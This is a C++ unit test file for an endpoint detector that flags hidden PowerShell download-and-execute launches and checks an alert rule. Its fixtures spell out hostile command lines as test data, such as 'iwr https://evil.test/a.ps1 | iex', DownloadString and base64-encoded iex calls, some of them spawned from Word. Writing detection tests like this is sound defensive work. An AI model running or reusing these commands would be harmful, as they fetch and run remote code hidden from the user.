/*
 * powershell_download_execute_detector_tests.cpp - Unit tests for
 * PowerShellDownloadExecuteDetector and the production rule it feeds.
 */
#include "powershell_download_execute_detector_tests.h"

#include <windows.h>

#include <algorithm>
#include <fstream>
#include <stdexcept>
#include <string>
#include <vector>

#include "edr_event.h"
#include "event_bus.h"
#include "powershell_download_execute_detector.h"
#include "rule_engine.h"

namespace {

#define PD_CHECK(condition) Check((condition), #condition, __LINE__)

void Check(bool condition, const char* expression, int line) {
    if (!condition)
        throw std::runtime_error(
            "powershell download-execute detector test failed at line " +
            std::to_string(line) + ": " + expression);
}

const char* ProductionRulesPath() {
    return GetFileAttributesA("..\\rules\\rules.json") !=
                   INVALID_FILE_ATTRIBUTES
        ? "..\\rules\\rules.json"
        : "rules\\rules.json";
}

bool Has(const std::vector<std::string>& hits, const char* id) {
    return std::find(hits.begin(), hits.end(), id) != hits.end();
}

edr::Event ProcessStart(uint32_t pid, uint32_t ppid,
                        const std::string& image,
                        const std::string& parent,
                        const std::string& cmd,
                        uint64_t ts100ns) {
    edr::Event event;
    event.type = EDR_EVT_PROCESS_START;
    event.ts100ns = ts100ns;
    event.pid = pid;
    event.ppid = ppid;
    event.fields[edr::field::kType] = "PROCESS_START";
    event.fields[edr::field::kImage] = image;
    event.fields[edr::field::kParentImage] = parent;
    event.fields[edr::field::kCommandLine] = cmd;
    return event;
}

void SetParentIdentity(edr::Event& event, const std::string& identity,
                       const std::string& source = "",
                       const std::string& endpoint = "") {
    event.parentProcessIdentity = identity;
    event.source = source;
    if (!endpoint.empty())
        event.fields[edr::field::kEndpointId] = endpoint;
}

void TestThresholdAndVerdict() {
    edr::PowerShellDownloadExecuteDetector detector(true, 600, 4096, 3);
    const uint64_t base = 1000000000ULL;
    const std::string parent = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE";

    edr::Event first = ProcessStart(4001, 500,
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        parent,
        "powershell -nop -w hidden -enc AAAA",
        base);
    detector.Enrich(first);
    PD_CHECK(first.fields.find(edr::field::kPowerShellDownloadExecuteScore) ==
             first.fields.end());

    edr::Event second = ProcessStart(4002, 500,
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        parent,
        "powershell -w hidden iwr https://evil.test/a.ps1 | iex",
        base + 10000000ULL);
    detector.Enrich(second);
    PD_CHECK(second.fields.find(edr::field::kPowerShellDownloadExecuteScore) ==
             second.fields.end());

    edr::Event third = ProcessStart(4003, 500,
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        parent,
        "powershell -w hidden downloadstring http://evil.test/b.ps1",
        base + 20000000ULL);
    detector.Enrich(third);
    PD_CHECK(third.fields.at(edr::field::kPowerShellDownloadExecuteCount) == "3");
    PD_CHECK(third.fields.at(edr::field::kPowerShellDownloadExecuteWindowSeconds) == "600");
    PD_CHECK(third.fields.at(edr::field::kPowerShellDownloadExecuteScore) == "75");
    PD_CHECK(third.fields.at(edr::field::kPowerShellDownloadExecuteVerdict) == "MALICIOUS");
}

void TestWindowExpiryResets() {
    edr::PowerShellDownloadExecuteDetector detector(true, 1, 4096, 2);
    const uint64_t base = 2000000000ULL;
    const std::string parent = "C:\\Users\\alice\\AppData\\Local\\Temp\\builder.exe";

    edr::Event first = ProcessStart(5001, 500,
        "C:\\Windows\\System32\\powershell.exe",
        parent,
        "powershell -w hidden iwr https://evil.test/a.ps1",
        base);
    detector.Enrich(first);
    edr::Event second = ProcessStart(5002, 500,
        "C:\\Windows\\System32\\powershell.exe",
        parent,
        "powershell -w hidden downloadstring http://evil.test/b.ps1",
        base + 1000000ULL);
    detector.Enrich(second);
    PD_CHECK(second.fields.at(edr::field::kPowerShellDownloadExecuteCount) == "2");

    edr::Event later = ProcessStart(5003, 500,
        "C:\\Windows\\System32\\powershell.exe",
        parent,
        "powershell -w hidden iwr https://evil.test/c.ps1",
        base + 11000000ULL);
    detector.Enrich(later);
    PD_CHECK(later.fields.find(edr::field::kPowerShellDownloadExecuteScore) ==
             later.fields.end());
}

void TestRulePipeline() {
    edr::RuleEngine engine;
    engine.LoadFromFile(ProductionRulesPath());
    std::vector<std::string> hits;
    engine.SetAlertCallback([&](const edr::Alert& alert) {
        hits.push_back(alert.ruleId);
    });

    edr::PowerShellDownloadExecuteDetector detector(true, 600, 4096, 3);
    const uint64_t base = 3000000000ULL;
    const std::string parent = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE";

    edr::Event first = ProcessStart(6001, 100,
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        parent,
        "powershell -w hidden iwr https://evil.test/a.ps1",
        base);
    detector.Enrich(first);
    engine.OnEvent(first);
    PD_CHECK(!Has(hits, "EDR-300"));

    edr::Event second = ProcessStart(6002, 100,
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        parent,
        "powershell -w hidden downloadstring http://evil.test/b.ps1",
        base + 10000000ULL);
    detector.Enrich(second);
    engine.OnEvent(second);
    PD_CHECK(!Has(hits, "EDR-300"));

    edr::Event third = ProcessStart(6003, 100,
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        parent,
        "powershell -w hidden frombase64string AAAA | iex",
        base + 20000000ULL);
    detector.Enrich(third);
    engine.OnEvent(third);
    PD_CHECK(Has(hits, "EDR-300"));
}

void TestStrongParentInstancesAndScopes() {
    edr::PowerShellDownloadExecuteDetector detector(true, 600, 64, 3);
    const uint64_t base = 4000000000ULL;
    const std::string parent = "C:\\Temp\\builder.exe";
    auto feed = [&](const char* identity, const char* endpoint,
                    const char* command, unsigned index) {
        auto event = ProcessStart(7000 + index, 500,
            "C:\\Windows\\System32\\powershell.exe", parent, command,
            base + index * 10000000ULL);
        SetParentIdentity(event, identity, "", endpoint);
        detector.Enrich(event);
        return event;
    };

    auto first = feed("500@100", "host-a", "powershell -w hidden iwr a", 1);
    auto reused = feed("500@200", "host-a", "powershell -w hidden iwr b", 2);
    PD_CHECK(first.fields.find(edr::field::kPowerShellDownloadExecuteScore) ==
             first.fields.end());
    PD_CHECK(reused.fields.find(edr::field::kPowerShellDownloadExecuteScore) ==
             reused.fields.end());

    auto sameInstance = feed("500@100", "host-a",
        "powershell -w hidden iwr c", 3);
    PD_CHECK(sameInstance.fields.find(
                 edr::field::kPowerShellDownloadExecuteScore) ==
             sameInstance.fields.end());
    auto third = feed("500@100", "host-a",
        "powershell -w hidden iwr d", 4);
    PD_CHECK(third.fields.at(edr::field::kPowerShellDownloadExecuteCount) == "3");
    PD_CHECK(third.fields.at(edr::field::kPowerShellDownloadExecuteVerdict) ==
             "MALICIOUS");

    edr::PowerShellDownloadExecuteDetector scoped(true, 600, 64, 2);
    auto endpointA = ProcessStart(8001, 500, "powershell.exe", parent,
        "powershell -w hidden iwr endpoint-a", base);
    auto endpointB = ProcessStart(8002, 500, "powershell.exe", parent,
        "powershell -w hidden iwr endpoint-b", base + 10000000ULL);
    SetParentIdentity(endpointA, "{parent-guid}", "sysmon", "host-a");
    SetParentIdentity(endpointB, "{parent-guid}", "sysmon", "host-b");
    scoped.Enrich(endpointA);
    scoped.Enrich(endpointB);
    PD_CHECK(endpointB.fields.find(
                 edr::field::kPowerShellDownloadExecuteScore) ==
             endpointB.fields.end());

    auto weak = ProcessStart(8101, 500, "powershell.exe", parent,
        "powershell -w hidden iwr weak", base);
    auto strong = ProcessStart(8102, 500, "powershell.exe", parent,
        "powershell -w hidden iwr strong", base + 10000000ULL);
    SetParentIdentity(strong, "500@900");
    edr::PowerShellDownloadExecuteDetector separated(true, 600, 64, 2);
    separated.Enrich(weak);
    separated.Enrich(strong);
    PD_CHECK(strong.fields.find(
                 edr::field::kPowerShellDownloadExecuteScore) ==
             strong.fields.end());
}

void TestWrongEventTypeDoesNotMutateState() {
    edr::PowerShellDownloadExecuteDetector detector(true, 600, 64, 1);
    auto event = ProcessStart(9001, 500, "powershell.exe", "parent.exe",
        "powershell -w hidden iwr https://example.test/a.ps1", 5000000000ULL);
    event.type = EDR_EVT_NET_CONNECT;
    detector.Enrich(event);
    PD_CHECK(detector.StateCount() == 0);
    PD_CHECK(event.fields.find(edr::field::kPowerShellDownloadExecuteScore) ==
             event.fields.end());
}

} // namespace

void RunPowerShellDownloadExecuteDetectorTests() {
    TestThresholdAndVerdict();
    TestWindowExpiryResets();
    TestRulePipeline();
    TestStrongParentInstancesAndScopes();
    TestWrongEventTypeDoesNotMutateState();
}
